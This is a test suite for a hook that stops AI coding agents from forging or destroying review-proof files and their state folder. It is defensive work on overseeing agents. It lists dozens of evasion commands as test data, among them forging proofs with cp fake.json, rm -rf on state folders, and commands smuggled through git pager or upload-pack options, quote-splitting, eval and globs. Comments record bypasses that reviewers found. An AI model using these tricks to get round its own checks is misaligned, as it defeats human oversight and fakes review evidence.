#!/usr/bin/env node

import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";

const hookPath = path.join(path.dirname(fileURLToPath(import.meta.url)), "review-proof-guard.mjs");

function run(payload) {
  return spawnSync(process.execPath, [hookPath], {
    encoding: "utf8",
    input: JSON.stringify(payload),
  });
}

function assertEntrypointDenied(payload, reason, label) {
  const result = run(payload);
  assert.equal(result.error, undefined, `${label}: hook process must spawn`);
  assert.equal(result.status, 0, `${label}: hook exits successfully after denying`);
  assert.equal(result.signal, null, `${label}: hook must not terminate by signal`);
  assert.equal(result.stderr, "", `${label}: hook must not write stderr`);
  const response = JSON.parse(result.stdout);
  assert.equal(response?.hookSpecificOutput?.permissionDecision, "deny", `${label}: must deny`);
  assert.match(response?.hookSpecificOutput?.permissionDecisionReason || "", reason, `${label}: expected deny reason`);
}

function assertEntrypointAllowed(payload, label) {
  const result = run(payload);
  assert.equal(result.error, undefined, `${label}: hook process must spawn`);
  assert.equal(result.status, 0, `${label}: hook exits successfully when allowing`);
  assert.equal(result.signal, null, `${label}: hook must not terminate by signal`);
  assert.equal(result.stderr, "", `${label}: hook must not write stderr`);
  assert.equal(result.stdout, "", `${label}: must allow`);
}

// 2026-11-23: proof files are read with the Read/Grep/Glob tools; every shell
// command naming one stays refused, plain reads included (a read-only-chain
// exemption was reverted after Codex and Taha found writes it let through, PR #2396).
const PROOF = ".claude/session-state/codex-review-f8987ca2e979c16a0fdf4db6ca2f49f41600e7c9.json";
const PROOF_NAME = PROOF.split("/").pop();
// 2026-12-04 (Mason): ONE plain read, or ONE plain copy out to an absolute folder
// outside every `.claude`, is allowed (workers W1-W3 were refused at closeout).
// The copy target is checked on disk, so these use a fresh temporary folder.
const OUT = mkdtempSync(path.join(os.tmpdir(), "crx-proof-out-")).replace(/\\/g, "/");
for (const [tool_name, command] of [
  ["Bash", `cat /c/CRX_wt/pr-1985/${PROOF}`],
  ["Bash", `head -n 40 ${PROOF}`],
  ["Bash", `cp /c/CRX_wt/x/${PROOF} ${OUT}/`],
  ["Bash", `cp "C:/CRX_wt/x/${PROOF}" "${OUT}/new-folder/${PROOF_NAME}"`],
  ["PowerShell", `Get-Content C:\\CRX_wt\\x\\${PROOF.replace(/\//g, "\\")}`],
  ["PowerShell", `Copy-Item -Path C:\\CRX_wt\\x\\${PROOF.replace(/\//g, "\\")} -Destination ${OUT.replace(/\//g, "\\")}\\`],
  ["PowerShell", `Copy-Item C:/CRX_wt/x/${PROOF} ${OUT}/${PROOF_NAME}`],
]) assertEntrypointAllowed({ tool_name, tool_input: { command } }, `plain proof read/copy-out: ${command}`);
// Terra, 2026-12-04: no overwrite of an existing file (or a link already there), and
// no folder that is a link into a state folder.
writeFileSync(`${OUT}/${PROOF_NAME}`, "{}");
mkdirSync(`${OUT}/repo/.claude/session-state`, { recursive: true });
symlinkSync(`${OUT}/repo/.claude/session-state`, `${OUT}/innocent`, "junction");
for (const command of [
  `cp ${PROOF} ${OUT}/`,
  `cp ${PROOF} ${OUT}/${PROOF_NAME}`,
  `cp ${PROOF} ${OUT}/innocent/`,
  `cp ${PROOF} ${OUT}/innocent/${PROOF_NAME}`,
]) assertEntrypointDenied({ tool_name: "Bash", tool_input: { command } }, /REVIEW PROOF GUARD/, `copy-out never overwrites or follows a link into state: ${command}`);
rmSync(OUT, { recursive: true, force: true });
// …and nothing that writes, moves, renames or lands in a state folder.
for (const [tool_name, command] of [
  ["Bash", `cp fake.json ${PROOF}`],
  ["Bash", `cp /c/x/fake.json /c/CRX_wt/x/${PROOF}`],
  ["Bash", `cp ${PROOF} /c/CRX_wt/y/.claude/session-state/`],
  ["Bash", `cp ${PROOF} /c/CRX_wt/y/.claude/`],
  ["Bash", `cp ${PROOF} /c/Claude/x/../../CRX_wt/y/.claude/session-state/`],
  ["Bash", `cp ${PROOF} /c/Claude/proofs/codex-review-0000000000000000000000000000000000000000.json`],
  ["Bash", `cp ${PROOF} relative/dir/`],
  ["Bash", `cp ${PROOF} $HOME/x/`],
  ["Bash", `cp ${PROOF} /c/Claude/*/`],
  ["Bash", `cp -path ${PROOF} /c/Claude/x/`],
  ["Bash", `cp -t /c/Claude/x/ ${PROOF}`],
  ["Bash", `cp ${PROOF} C:\\Claude\\x\\`],
  ["Bash", `cp ${PROOF} /c/Claude/x/ && rm -f ${PROOF}`],
  ["Bash", `cp ${PROOF} /c/Claude/x/; cp fake.json ${PROOF}`],
  ["Bash", `mv ${PROOF} /c/Claude/x/`],
  ["Bash", `cat ${PROOF} > /c/Claude/x/${PROOF_NAME}`],
  ["Bash", `cat /c/Claude/x/${PROOF_NAME}`],
  ["Bash", `cp '${PROOF}' /c/Claude/x/`],
  ["PowerShell", `Move-Item ${PROOF} C:/Claude/x/`],
  ["PowerShell", `Copy-Item C:/x/fake.json C:/CRX_wt/x/${PROOF}`],
  ["PowerShell", `Copy-Item ${PROOF} C:/Claude/x/ -Force; Remove-Item ${PROOF}`],
  ["PowerShell", `Copy-Item ${PROOF} $env:TEMP\\`],
  ["PowerShell", `Set-Content ${PROOF} "{}"`],
]) assertEntrypointDenied({ tool_name, tool_input: { command } }, /REVIEW PROOF GUARD/, `copy-out exemption stays narrow: ${command}`);
for (const command of [
  `cat ${PROOF} | head -20`,
  `jq .verdict ${PROOF}`,
  `ls -t .claude/session-state/codex-review-*.json | head -3`,
  `cd /c/CRX_wt/x && grep -n "verdict\\|model" ${PROOF} 2>&1 | head -5`,
  `S=.claude/session-state; cat $S/sol-rounds.jsonl | tail -5; echo; ls -la $S/codex-review-*.json`,
  `grep -o '"model":"[^"]*"' ${PROOF} 2>/dev/null`,
  `gh pr checks 1985 --repo o/r 2>&1 | sort | uniq -c; cat ${PROOF} | head`,
  `git -C /c/CRX_wt/x log --oneline -3; ls -l ${PROOF}`,
  `find /c/CRX_wt -maxdepth 6 -name "codex-review-71e3066e*.json" 2>/dev/null | head`,
  `cat .claude/session-state/owner-approval-x.json; ls AUTOPILOT.on`,
]) assertEntrypointDenied({ tool_name: "Bash", tool_input: { command } }, /REVIEW PROOF GUARD/, `shell read stays refused: ${command}`);
for (const tool_name of ["Grep", "Glob"]) assertEntrypointAllowed({ tool_name, tool_input: { pattern: "verdict", path: `C:/CRX_wt/x/${PROOF}` } }, `${tool_name} of a proof file`);
assertEntrypointAllowed({ tool_name: "Read", tool_input: { file_path: `C:/CRX_wt/x/${PROOF}` } }, "Read of a proof file");
for (const command of [
  `cat x > ${PROOF}`,
  `cat a.json | tee ${PROOF}`,
  `cat ${PROOF}; rm -f ${PROOF}`,
  `cat ${PROOF} && cp fake.json ${PROOF}`,
  `cat $(echo ${PROOF})`,
  `cat ${PROOF} | sort -o ${PROOF}`,
  `cp fake.json ${PROOF}`,
  `S=$(echo x); cat ${PROOF}`,
  `find .claude/session-state -name "codex-review-*.json" -delete`,
  `find . -name "codex-review-*.json" -exec cp fake.json {} ;`,
  `sort -o ${PROOF} ${PROOF}`,
  // Codex GitHub review, PR #2396: attached and quoted spellings of the same writes.
  `cat a | sort -o${PROOF}`,
  `cat a | sort "-o" ${PROOF}`,
  `cat a | sort --output=${PROOF}`,
  `cat a | sort -r ${PROOF}`,
  `git diff "--output=${PROOF}"`,
  `git log --output ${PROOF}`,
  `git -C /c/x show --out=${PROOF} HEAD`,
  `find . -name "codex-review-*.json" "-delete"`,
  `find . -name x -fprint ${PROOF}`,
  `find . -name x \\-delete; ls ${PROOF}`,
  `git -c core.pager='cp fake.json ${PROOF}' log -1`,
  `GIT_PAGER='cp fake.json ${PROOF}' git log -1`,
  `cat a.json & cp fake.json ${PROOF}`,
  `X='$(cp fake.json ${PROOF})'; echo \${X@P}`,
  `ls ${PROOF} |& cp fake.json ${PROOF}`,
  `git fetch --upload-pack='cp fake.json ${PROOF}' /c/x`,
  `git -C /c/x fetch -q origin main; cat ${PROOF}`,
  `git -C /c/x diff --output=${PROOF}`,
  `ls ${PROOF}; uniq a.json ${PROOF}`,
  `cat ${PROOF}; sed -i s/a/b/ ${PROOF}`,
  `cat ${PROOF}; node -e "require('fs').writeFileSync('${PROOF}','{}')"`,
  `grep x ${PROOF}; echo {} >> ${PROOF}`,
  `cat ${PROOF} "$(rm -f ${PROOF})"`,
  `grep x ${PROOF}; python - <<'EOF'\nopen('${PROOF}','w')\nEOF`,
]) assertEntrypointDenied({ tool_name: "Bash", tool_input: { command } }, /REVIEW PROOF GUARD/, `still refused: ${command}`);
assertEntrypointDenied({ tool_name: "Write", tool_input: { file_path: `C:/CRX_wt/x/${PROOF}`, content: "{}" } }, /REVIEW PROOF GUARD/, "Write of a proof file");

// Native Codex apply_patch passes its patch as a raw tool_input STRING, while
// other clients nest it in patch. Both real JSON/stdin shapes must route their
// destination headers through the same protection and preserve documentation
// prose as an allowed non-destination.
const protectedPatchTargets = [
  { path: ".husky/pre-push", reason: /through a path field/ },
  { path: ".github/workflows/ci.yml", reason: /through a path field/ },
  { path: ".coderabbit.yaml", reason: /through a path field/ },
  { path: ".claude/session-state/claude-review-push.json", reason: /review proof files are wrapper-owned/ },
  { path: ".claude/session-state/untrusted-state.json", reason: /review state directory/ },
];
for (const { path: target, reason } of protectedPatchTargets) {
  for (const [shape, tool_input] of [
    ["raw", `*** Begin Patch\n*** Update File: ${target}\n@@\n-old\n+new\n*** End Patch`],
    ["structured", { patch: `*** Begin Patch\n*** Update File: ${target}\n@@\n-old\n+new\n*** End Patch` }],
    ["raw-move", `*** Begin Patch\n*** Update File: docs/guard-notes.md\n*** Move to: ${target}\n@@\n-old\n+new\n*** End Patch`],
    ["structured-move", { patch: `*** Begin Patch\n*** Update File: docs/guard-notes.md\n*** Move to: ${target}\n@@\n-old\n+new\n*** End Patch` }],
  ]) {
    assertEntrypointDenied({ tool_name: "apply_patch", tool_input }, reason, `${shape} patch to ${target}`);
  }
}
// A Delete header must not use the ack valve, which is intentionally only for a
// native Write/Edit to the exact acknowledgment file.
for (const patch of [
  "*** Begin Patch\n*** Delete File: .claude/session-state/stop-wrap-ack.json\n*** End Patch",
  "*** Begin Patch\n*** Update File: docs/guard-notes.md\n*** Move to: .claude/session-state/stop-wrap-ack.json\n@@\n-old\n+{}\n*** End Patch",
]) {
  for (const tool_input of [patch, { patch }]) {
    assertEntrypointDenied(
      { tool_name: "apply_patch", tool_input },
      /review state directory/,
      "patch move/delete cannot use the ack valve",
    );
  }
}
for (const [shape, patch] of [
  ["doc-edit", "*** Begin Patch\n*** Update File: docs/guard-notes.md\n@@\n-old\n+This prose mentions .husky/pre-push and .claude/session-state/claude-review-forged.json.\n*** End Patch"],
  ["doc-move", "*** Begin Patch\n*** Update File: docs/guard-notes.md\n*** Move to: docs/guard-notes-moved.md\n@@\n-old\n+This prose mentions .github/workflows/ci.yml and .coderabbit.yaml.\n*** End Patch"],
]) {
  for (const tool_input of [patch, { patch }]) {
    assertEntrypointAllowed({ tool_name: "apply_patch", tool_input }, shape);
  }
}
// A raw native patch inherits the event's cwd when no nested tool workdir/cwd
// exists. Exercise Windows, POSIX, and `..` spellings through the real stdin
// entrypoint; the final case confirms nested workdir remains more specific.
for (const [cwd, tool_input] of [
  ["C:\\repo\\.claude\\hooks", "*** Begin Patch\n*** Update File: review-proof-guard.mjs\n@@\n-old\n+new\n*** End Patch"],
  ["/repo/.claude/hooks", { patch: "*** Begin Patch\n*** Update File: codex-push-lib.mjs\n@@\n-old\n+new\n*** End Patch" }],
  ["/repo/.claude/hooks/../hooks", "*** Begin Patch\n*** Update File: docs/guard-notes.md\n*** Move to: review-proof-guard.mjs\n@@\n-old\n+new\n*** End Patch"],
]) {
  assertEntrypointDenied(
    { tool_name: "apply_patch", cwd, tool_input },
    /through a path field/,
    `event cwd resolves patch destination: ${cwd}`,
  );
}
assertEntrypointAllowed(
  {
    tool_name: "apply_patch",
    cwd: ".claude/hooks",
    tool_input: { workdir: "../../docs", patch: "*** Begin Patch\n*** Update File: notes.md\n@@\n-old\n+mentions .claude/hooks/review-proof-guard.mjs\n*** End Patch" },
  },
  "nested workdir remains more specific than event cwd",
);
assertEntrypointDenied(
  {
    tool_name: "apply_patch",
    cwd: ".claude",
    tool_input: { workdir: "hooks", patch: "*** Begin Patch\n*** Update File: review-proof-guard.mjs\n@@\n-old\n+new\n*** End Patch" },
  },
  /through a path field/,
  "a nested relative workdir resolves from event cwd",
);

for (const payload of [
  { tool_name: "Write", tool_input: { file_path: ".claude/session-state/claude-review-push.json", content: "{}" } },
  { tool_name: "Edit", tool_input: { file_path: "C:\\repo\\.claude\\session-state\\codex-review-abc.json" } },
  { tool_name: "mcp__filesystem__write_file", tool_input: { path: ".claude/session-state/claude-review-push.json" } },
  { tool_name: "Bash", tool_input: { command: "echo {} > .claude/session-state/claude-review-push.json" } },
  { tool_name: "PowerShell", tool_input: { command: "Remove-Item .claude/session-state/codex-review-abc.json" } },
  { tool_name: "Bash", tool_input: { command: "cd .claude/session-state" } },
  { tool_name: "Bash", tool_input: { command: "cd .claude && cd session-state && printf '{}' >claude-review-push.json" } },
  { tool_name: "Bash", tool_input: { command: 'pushd ".claude/session-state" && ls' } },
  { tool_name: "PowerShell", tool_input: { command: "Set-Location -Path .claude\\session-state" } },
  { tool_name: "PowerShell", tool_input: { command: "Set-Location -LiteralPath 'C:\\repo\\.claude\\session-state'" } },
  // Unresolvable cd target + state-dir mention elsewhere stays fail-closed.
  { tool_name: "Bash", tool_input: { command: 'X=.claude/session-state; cd "$X"' } },
  { tool_name: "Bash", tool_input: { command: "cd session-state/sub" } },
  // CodeRabbit PR #423: option tokens and shell-joined quoting must not hide
  // the real destination from the target parser.
  { tool_name: "Bash", tool_input: { command: "cd -- .claude/session-state" } },
  { tool_name: "Bash", tool_input: { command: "cd -P .claude/session-state" } },
  { tool_name: "Bash", tool_input: { command: 'cd .claude/"session-state"' } },
  { tool_name: "PowerShell", tool_input: { command: "Set-Location -Path:.claude\\session-state" } },
  // Round 2: a Bash escape is dropped by the shell, so this cd really enters
  // the state dir — the decoded target must be checked as well.
  { tool_name: "Bash", tool_input: { command: "cd .claude/session-\\state" } },
  // Opus review 2026-08-19: a NEWLINE also separates cd invocations. The old
  // \s+ argument separator swallowed line breaks, so only the FIRST cd's
  // target was ever resolved and `cd /tmp\ncd .claude/session-state` passed.
  { tool_name: "Bash", tool_input: { command: "cd /tmp\ncd .claude/session-state" } },
  { tool_name: "Bash", tool_input: { command: "cd /tmp\r\ncd .claude/session-state" } },
  { tool_name: "Bash", tool_input: { command: "set -e\ncd /c/repo\ncd .claude/session-state\nls" } },
  { tool_name: "Bash", tool_input: { command: "cd /tmp\ncd .claude/session-state\nprintf '{}' > proof.json" } },
  // Split-quote runs join into ONE path in the shell; the token parser must
  // join adjacent quoted/unquoted segments the same way.
  { tool_name: "Bash", tool_input: { command: 'cd ".claude/session"-state' } },
  { tool_name: "Bash", tool_input: { command: "cd '.claude/session'-state" } },
  // PowerShell's other cd verb.
  { tool_name: "PowerShell", tool_input: { command: "Push-Location .claude\\session-state" } },
  // Glob metacharacters make a cd target statically unresolvable; with the
  // state dir mentioned elsewhere in the same command, that stays fail-closed.
  { tool_name: "Bash", tool_input: { command: "cd .claude/session-stat[e] && cat .claude/session-state/latest.json" } },
  { tool_name: "Bash", cwd: "C:\\repo\\.claude\\session-state", tool_input: { command: "printf {} > harmless-name.json" } },
  { tool_name: "Bash", tool_input: { command: "printf {} > codex-review-forged.json" } },
  { tool_name: "Bash", tool_input: { command: "rm codex-review-forged.json;ls" } },
  // Codex round-4: patch-style payloads carry the destination in free-form text.
  { tool_name: "apply_patch", tool_input: { patch: "*** Add File: .claude/session-state/claude-review-push.json\n+{}" } },
  { tool_name: "mcp__codex__apply_patch", tool_input: { input: "*** Update File: .claude/session-state/codex-review-abc.json" } },
  // Opus review 2026-08-19 round 4 — proven cd bypasses. A quoted, escaped,
  // eval-wrapped, or composed verb still executes as `cd` in the shell, so the
  // scan must see through each disguise.
  { tool_name: "Bash", tool_input: { command: 'eval "cd .claude/session-state"' } },
  { tool_name: "Bash", tool_input: { command: '"cd" .claude/session-state' } },
  { tool_name: "Bash", tool_input: { command: "'cd' .claude/session-state" } },
  { tool_name: "Bash", tool_input: { command: "\\cd .claude/session-state" } },
  { tool_name: "Bash", tool_input: { command: 'c"d" .claude/session-state' } },
  // $IFS glued to the verb leaves an empty argument run — statically
  // unresolvable, so it fails closed with the state dir mentioned.
  { tool_name: "Bash", tool_input: { command: "cd$IFS.claude/session-state" } },
  // A backslash line continuation splices into ONE invocation — both the LF
  // and the CRLF form (CodeRabbit PR #423: a Windows checkout's continuation
  // ends `\<CR><LF>`, which must splice the same way).
  { tool_name: "Bash", tool_input: { command: "cd \\\n.claude/session-state" } },
  { tool_name: "Bash", tool_input: { command: "cd \\\r\n.claude/session-state" } },
  // PowerShell's default Set-Location alias.
  { tool_name: "PowerShell", tool_input: { command: "sl .claude\\session-state" } },
  // ANSI-C quoting resolves escapes before the shell runs the command.
  { tool_name: "Bash", tool_input: { command: "cd $'\\x2eclaude/session\\x2dstate'" } },
  // Round 4: destroying/moving the state dir (it holds the applied-source
  // ledger) is denied outright when a destructive verb appears with it.
  { tool_name: "Bash", tool_input: { command: "rm -rf .claude/session-state" } },
  { tool_name: "PowerShell", tool_input: { command: "Remove-Item -Recurse -Force C:\\repo\\.claude\\session-state" } },
  { tool_name: "Bash", tool_input: { command: "mv .claude/session-state /tmp/aside" } },
  // Round 4: the applied-source ledger itself is proof-protected — direct
  // writes/edits/deletes naming it are denied on every channel.
  { tool_name: "Write", tool_input: { file_path: "C:\\repo\\.claude\\session-state\\applied-source-ledger.json", content: "[]" } },
  { tool_name: "Bash", tool_input: { command: "printf [] > applied-source-ledger.json" } },
  { tool_name: "Bash", tool_input: { command: "node -e \"require('fs').unlinkSync('.claude/session-state/applied-source-ledger.json')\"" } },
  // Opus review 2026-08-19 round 5 (F4): cmd.exe glues the verb to its target
  // (`cd/d`, `cd.claude`), and a composed/quoted verb hides the glue. The
  // deglue pass must separate verb from path so the target is resolved.
  { tool_name: "Bash", tool_input: { command: "cd.claude/session-state" } },
  { tool_name: "cmd", tool_input: { command: "cd/d C:\\repo\\.claude\\session-state" } },
  { tool_name: "Bash", tool_input: { command: 'c"d".claude/session-state' } },
  { tool_name: "PowerShell", tool_input: { command: "chdir.claude\\session-state" } },
  // (F5): a state-dir move/pipe leaves the location verb with an EMPTY target
  // run — statically unresolvable, so it fails closed when the state dir is
  // named elsewhere in the same command.
  { tool_name: "PowerShell", tool_input: { command: "Get-Content .claude/session-state/x.json | sl" } },
  // (F6): destroying/moving the .claude PARENT directory takes the state dir
  // (and the applied-source ledger) with it — denied when a destructive verb
  // names .claude itself, not just the session-state subpath.
  { tool_name: "Bash", tool_input: { command: "rm -rf .claude" } },
  { tool_name: "Bash", tool_input: { command: "mv .claude /tmp/aside" } },
  { tool_name: "PowerShell", tool_input: { command: "Remove-Item -Recurse -Force .claude" } },
  // Opus review 2026-08-19 round 6 — the destructive-verb net and proof-path
  // matcher were hardened for ONE spelling while the cd net already scanned
  // every normalized view. Each of these EXECUTES as the real command in the
  // shell and was a proven bypass of the raw-only scans.
  // Quote-split / composed destructive verb, still names the state dir.
  { tool_name: "Bash", tool_input: { command: 'r"m" -rf .claude/session-state' } },
  { tool_name: "Bash", tool_input: { command: "'rm' -rf .claude/session-state" } },
  { tool_name: "Bash", tool_input: { command: 'm"v" .claude/session-state /tmp/aside' } },
  // Backslash-dropped `.claude` ancestor: bash drops the unquoted `\`, so
  // `.clau\de` executes as `.claude`.
  { tool_name: "Bash", tool_input: { command: "rm -rf .clau\\de" } },
  { tool_name: "Bash", tool_input: { command: "rm -rf .clau\\de/session-state" } },
  // `find` deletes by traversal, never naming the basename — a delete/exec
  // action on the state dir (or its `.claude` parent) is treated as destructive.
  { tool_name: "Bash", tool_input: { command: "find .claude/session-state -delete" } },
  { tool_name: "Bash", tool_input: { command: "find .claude -delete" } },
  { tool_name: "Bash", tool_input: { command: "find .claude/session-state -type f -exec rm {} \\;" } },
  { tool_name: "Bash", tool_input: { command: "find .claude -execdir rm {} +" } },
  // Quote/backslash-split ledger or proof filename: the shell joins the tokens
  // into the real basename, disarming C3 or forging a proof.
  { tool_name: "Bash", tool_input: { command: 'printf "[]" > .claude/session-state/applied-source"-"ledger.json' } },
  { tool_name: "Bash", tool_input: { command: "printf [] > applied-source\\-ledger.json" } },
  { tool_name: "Bash", tool_input: { command: 'printf {} > codex-review"-"forged.json' } },
  // Opus review 2026-08-19 round 7 — the round-6 net still matched the state-dir
  // path and the destructive verbs LITERALLY. Each of these executes against the
  // real state dir but hid from the literal matcher:
  //   (a) a glob on the `.claude` / `session-state` / ledger component expands to
  //       the protected name at runtime (component-aware + glob-fail-closed);
  { tool_name: "Bash", tool_input: { command: "rm -rf .clau*/session-state" } },
  { tool_name: "Bash", tool_input: { command: "rm -rf .clau*/sess*" } },
  { tool_name: "Bash", tool_input: { command: "find .clau*/session-state -delete" } },
  { tool_name: "Bash", tool_input: { command: "mv .clau*/session-state/applied-source-ledger.jso* /tmp/x" } },
  //   (b) a `>`/`>>` write into the state dir overwrites a wrapper-owned file
  //       even with NO destructive verb and a globbed basename;
  { tool_name: "Bash", tool_input: { command: 'printf "[]" > .clau*/session-state/applied-source-ledger.jso*' } },
  //   (c) `git clean` / `rsync --delete` / `truncate` delete or zero files but
  //       were absent from the destructive-verb net.
  { tool_name: "Bash", tool_input: { command: "git clean -fdx .claude/session-state" } },
  { tool_name: "Bash", tool_input: { command: "rsync -a --delete /tmp/empty/ .claude/session-state/" } },
  { tool_name: "Bash", tool_input: { command: "truncate -s0 .claude/session-state/applied-source-ledger.json" } },
  //   (d) a cd whose target is unresolvable BUT whose own literal skeleton names
  //       a protected component (`.claude/session-$part`) enters the state dir at
  //       runtime — the whole `.claude/session-state` string is never spelled out,
  //       so the second-literal-reference test missed it (CodeRabbit PR #423, the
  //       auto-"addressed" marker was wrong — verified still-ALLOW before the fix).
  { tool_name: "Bash", tool_input: { command: "part=state; cd .claude/session-$part" } },
  { tool_name: "Bash", tool_input: { command: "X=session-state; cd .claude/$X" } },
  { tool_name: "Bash", tool_input: { command: "cd .clau[d]e/session-state" } },
  // Opus review 2026-08-19 round 8 (blind adversarial, both reviewers) —
  //   (a) short-lead glob on the `.claude` component: `.c*` / `.c*/s*` expand to
  //       `.claude` / `.claude/session-state` at runtime. The length-3 lead floor
  //       let a DOTTED 2-char lead (`.c`) through, because the ONLY protected name
  //       starting with `.` is `.claude` and `.c*` is already a real glob for it.
  //       The floor is now dotted-aware (min lead 2 when dotted, 3 otherwise).
  { tool_name: "Bash", tool_input: { command: "rm -rf .c*/s*" } },
  { tool_name: "Bash", tool_input: { command: "rm -rf .c*" } },
  { tool_name: "Bash", tool_input: { command: "mv .c*/s* /tmp/x" } },
  { tool_name: "Bash", tool_input: { command: "find .c*/s* -delete" } },
  { tool_name: "Bash", tool_input: { command: "cd .c*/s* && printf {} > x.json" } },
  //   (b) a native/MCP file tool (Write/Edit, move_file, delete_directory) whose
  //       path field is the state DIRECTORY itself — not a protected basename —
  //       moves or deletes the whole ledger + every proof at once, and the
  //       basename matcher never sees a protected filename. Deny any path
  //       candidate that ENTERS the state dir (session-state component, or the
  //       whole `.claude` parent). A forge-by-move whose DESTINATION lands in the
  //       state dir is caught the same way.
  { tool_name: "mcp__filesystem__move_file", tool_input: { source: ".claude/session-state", destination: "/tmp/aside" } },
  { tool_name: "mcp__filesystem__move_file", tool_input: { source: ".claude", destination: "/tmp/aside" } },
  { tool_name: "mcp__filesystem__delete_directory", tool_input: { path: ".claude/session-state" } },
  { tool_name: "mcp__filesystem__move_file", tool_input: { source: "/tmp/x.json", destination: ".claude/session-state/forged.json" } },
  // Ack-valve exemption is basename-EXACT: a lookalike suffix or any OTHER
  // session-state basename must STILL deny (only stop-wrap-ack.json is opened).
  { tool_name: "Write", tool_input: { file_path: ".claude/session-state/stop-wrap-ack.json.bak", content: "{}" } },
  { tool_name: "Write", tool_input: { file_path: ".claude/session-state/harmless.json", content: "{}" } },
  // The exemption is WRITE-destination-only and case-sensitive (CodeRabbit PR
  // #430): a move/delete that merely names the ack file (source OR destination),
  // and a case-variant name, must STILL deny — only a genuine Write/Edit to the
  // canonical lowercase path opens.
  { tool_name: "mcp__filesystem__move_file", tool_input: { source: ".claude/session-state/stop-wrap-ack.json", destination: "/tmp/x" } },
  { tool_name: "mcp__filesystem__move_file", tool_input: { source: "/tmp/x.json", destination: ".claude/session-state/stop-wrap-ack.json" } },
  { tool_name: "mcp__filesystem__delete_file", tool_input: { path: ".claude/session-state/stop-wrap-ack.json" } },
  { tool_name: "Write", tool_input: { file_path: ".claude/session-state/STOP-WRAP-ACK.JSON", content: "{}" } },
]) {
  const result = run(payload);
  assert.equal(result.status, 0);
  assert.match(result.stdout, /"permissionDecision":"deny"/);
}

assert.equal(run({ tool_name: "Write", tool_input: { file_path: "docs/review.md", content: "ok" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "node scripts/run-claude-review.mjs --scope base-main" } }).stdout, "");
// 2026-08-18 false-positive class: a cd to an UNRELATED literal directory plus a
// read-only mention of the state dir must be allowed — only the cd TARGET matters.
assert.equal(run({ tool_name: "Bash", tool_input: { command: 'cd "C:\\CRX_Manager\\.claude\\worktrees\\skills-audit-x" && wc -l src/app.ts; ls .claude/session-state 2>/dev/null' } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "cd /c/repo && cat .claude/session-state/README.md" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "cd .claude/hooks && node review-proof-guard.test.mjs" } }).stdout, "");
// Unresolvable target WITHOUT any state-dir mention is fine.
assert.equal(run({ tool_name: "Bash", tool_input: { command: 'cd "$HOME/projects" && ls' } }).stdout, "");
// Option tokens before an UNRELATED literal target must not re-trigger the
// old "cd anywhere + state-dir mention" false positive.
const optionAllow = run({ tool_name: "Bash", tool_input: { command: "cd -- /c/repo && ls .claude/session-state 2>/dev/null" } });
assert.equal(optionAllow.status, 0);
assert.equal(optionAllow.stdout, "");
// Multi-line commands whose cds all target innocent directories stay allowed —
// the newline fix must not turn every multi-line script into a false positive.
assert.equal(run({ tool_name: "Bash", tool_input: { command: "cd /c/repo\nnpm run test\nls .claude/session-state" } }).stdout, "");
assert.equal(run({ tool_name: "PowerShell", tool_input: { command: "Push-Location C:\\repo\nGet-ChildItem" } }).stdout, "");
// Round 4 non-regressions: `sl` must not swallow `sleep`; the sanctioned
// removal script is the allowed path and never names the ledger file; a
// destructive verb WITHOUT any state-dir mention stays allowed.
assert.equal(run({ tool_name: "Bash", tool_input: { command: "sleep 5 && ls .claude/session-state" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "node scripts/remove-applied-ledger-entry.mjs --name stale_probe" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "node scripts/remove-applied-ledger-entry.mjs --list" } }).stdout, "");
// Running and reading the migration proof minter stay allowed (PR #974 protects only writes).
for (const command of [
  "node scripts/write-apply-proofs.mjs --help",
  "cat scripts/write-apply-proofs-lib.mjs | head",
  "grep -n sha256 scripts/write-apply-proofs.mjs",
]) {
  assertEntrypointAllowed({ tool_name: "Bash", tool_input: { command } }, `proof minter run/read allowed: ${command}`);
}
assert.equal(run({ tool_name: "Bash", tool_input: { command: "rm -rf node_modules && npm install" } }).stdout, "");
// Round 5 non-regressions (F4/F5/F6): the deglue pass must not split a verb out
// of an unrelated word; an empty location target WITHOUT a state-dir mention is
// fine; and a destructive verb on a `.claude`-PREFIXED but distinct path
// (`.claude-cache`, `.clauderc`) must stay allowed — only bare `.claude` counts.
assert.equal(run({ tool_name: "Bash", tool_input: { command: "scandir.parse('.claude/session-state')" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "cd && ls /tmp" } }).stdout, "");
assert.equal(run({ tool_name: "PowerShell", tool_input: { command: "Get-Content foo.json | sl" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "rm -rf .claude-cache && rm -rf build/.clauderc" } }).stdout, "");
// Round 6 non-regressions: the new backslash-dropped and quote-stripped views
// must not manufacture a false `.claude` component or proof basename. A
// destructive verb on a `.claude`-PREFIXED-but-distinct path stays allowed even
// after the `\` is dropped, and a find-delete on an unrelated `.claudex` glob is
// fine — only bare `.claude` as a whole component with a delete/exec counts.
assert.equal(run({ tool_name: "Bash", tool_input: { command: "rm -rf build\\.clauderc-cache" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "find src -name '*.claudex' -delete" } }).stdout, "");
// Round 7 non-regressions: the component-aware / glob-fail-closed / new-verb net
// must not over-match. A glob with NO literal prefix (`*.js`), a destructive verb
// on an unrelated path, and `git clean` / `rsync --delete` / `truncate` that name
// no protected component all stay allowed. Only a glob whose LITERAL prefix could
// expand to `.claude` / `session-state` / the ledger — or a redirect INTO the
// state dir — is denied.
assert.equal(run({ tool_name: "Bash", tool_input: { command: "rm dist/*.js" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "rm -rf node_modules/.cache" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "echo hi > /tmp/out" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "echo x > .claude-notes.txt" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "git clean -fdx dist" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "rsync -a --delete /tmp/a/ /tmp/b/" } }).stdout, "");
